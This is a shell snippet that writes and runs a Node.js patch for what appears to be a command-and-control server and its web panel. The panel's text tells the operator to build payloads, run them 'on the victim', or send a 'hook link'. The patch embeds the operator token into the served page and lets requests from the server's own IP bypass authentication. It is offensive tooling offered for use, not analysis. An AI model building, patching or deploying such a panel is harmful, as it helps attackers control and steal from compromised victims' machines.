cat > fix3.js <<'EOF'
'use strict';
const fs=require('fs');
let s=fs.readFileSync('server.js','utf8');

s=s.replace("if(p==='/'||p==='/index.html')return send(res,200,'text/html',fs.readFileSync(path.join(ROOT,'web/index.html')));",
"if(p==='/'||p==='/index.html')return send(res,200,'text/html',fs.readFileSync(path.join(ROOT,'web/index.html'),'utf8').split('__TOKEN__').join(cfg.op));");

s=s.replace("return t===cfg.op || (req.socket.remoteAddress||'').includes('127.0.0.1');",
"const ra=req.socket.remoteAddress||'';return t===cfg.op || ra.includes('127.0.0.1') || ra.includes(IP);");

fs.writeFileSync('server.js',s);

let h=fs.readFileSync('web/index.html','utf8');
h=h.replace("let TOK=localStorage.st||'',","window.__T='__TOKEN__';let TOK=window.__T||localStorage.st||'',");
h=h.replace("function render(){\n const p=$('pane');p.innerHTML='';",
"function render(){\n const p=$('pane');p.innerHTML='';\n if(!sel){p.innerHTML='<div style=\"color:#5f7691;padding:22px;line-height:1.9\">No targets.<br>1. Build a payload with the top-bar buttons<br>2. Run it on the victim<br>3. Or send the hook link: <b>'+location.origin+'/h</b></div>';return}");
fs.writeFileSync('web/index.html',h);
console.log('patched');
EOF
node fix3.js